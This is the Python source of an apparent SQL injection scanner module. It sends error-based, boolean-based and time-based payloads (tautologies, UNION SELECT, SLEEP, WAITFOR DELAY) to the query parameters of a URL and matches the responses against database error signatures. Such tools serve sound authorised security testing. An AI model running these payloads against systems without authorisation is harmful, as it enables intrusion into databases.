#!/usr/bin/env python3
# modules/scanner/sqli.py - SQLi scanner (error / boolean / time)

import time
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from utils.color import green, red, yellow, cyan
from utils.http import get

ERROR_PAYLOADS = [
    "'",
    "''",
    "`",
    "\"",
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' /*",
    "1' ORDER BY 1--+",
    "1' ORDER BY 10--+",
    "1 UNION SELECT NULL--",
    "1 UNION SELECT NULL,NULL--",
    "1 AND 1=1",
    "1 AND 1=2",
]

ERROR_SIGS = [
    "sql syntax",
    "mysql_fetch",
    "ora-",
    "postgresql",
    "sqlite",
    "odbc",
    "jdbc",
    "syntax error",
    "unclosed quotation",
    "quoted string not properly terminated",
    "warning: mysql",
    "valid mysql result",
    "mysqlclient",
    "microsoft ole db",
    "odbc sql server",
    "sqlserver jdbc",
    "sqlite3::",
    "pg_query",
    "pg_exec",
    "supplied argument is not a valid mysql",
    "you have an error in your sql syntax",
]

TIME_PAYLOADS = [
    "1' AND SLEEP(5)--",
    "1 AND SLEEP(5)",
    "1'; WAITFOR DELAY '0:0:5'--",
    "1' WAITFOR DELAY '0:0:5'--",
    "1) AND SLEEP(5)--",
]

def inject(url, param, payload):
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    qs[param] = [payload]
    new_query = urlencode(qs, doseq=True)
    return urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))

def check_error(url, param):
    hits = []
    for p in ERROR_PAYLOADS:
        test_url = inject(url, param, p)
        r = get(test_url, timeout=8)
        if r is None:
            continue
        body = r.text.lower()
        for sig in ERROR_SIGS:
            if sig in body:
                hits.append({"param": param, "payload": p, "type": "error", "sig": sig})
                print(green(f"[+] Error-based SQLi → {param} = {p}  ({sig})"))
                break
    return hits

def check_boolean(url, param):
    # true vs false response length / content difference
    true_url = inject(url, param, "1 AND 1=1")
    false_url = inject(url, param, "1 AND 1=2")
    r1 = get(true_url, timeout=8)
    r2 = get(false_url, timeout=8)
    if r1 is None or r2 is None:
        return []
    if abs(len(r1.content) - len(r2.content)) > 50 or r1.text != r2.text:
        print(green(f"[+] Boolean-based SQLi → {param}"))
        return [{"param": param, "type": "boolean"}]
    return []

def check_time(url, param):
    hits = []
    for p in TIME_PAYLOADS:
        test_url = inject(url, param, p)
        start = time.time()
        r = get(test_url, timeout=12)
        elapsed = time.time() - start
        if r is not None and elapsed >= 4.5:
            print(green(f"[+] Time-based SQLi → {param} = {p}  ({elapsed:.1f}s)"))
            hits.append({"param": param, "payload": p, "type": "time", "elapsed": elapsed})
            break
    return hits

def run(url):
    print(cyan(f"\n[+] SQLi scanner → {url}"))
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    if not qs:
        print(yellow("[*] No query parameters found. Provide URL with params, e.g. ?id=1"))
        return []

    results = []
    for param in qs:
        print(yellow(f"[*] Testing param: {param}"))
        results.extend(check_error(url, param))
        results.extend(check_boolean(url, param))
        results.extend(check_time(url, param))

    if not results:
        print(red("[-] No SQLi detected with current payloads"))
    else:
        print(yellow(f"\n[*] Found {len(results)} potential SQLi"))
    return results

if __name__ == "__main__":
    import sys
    if len(sys.argv) < 2:
        print("Usage: python sqli.py <url_with_params>")
        sys.exit(1)
    run(sys.argv[1])
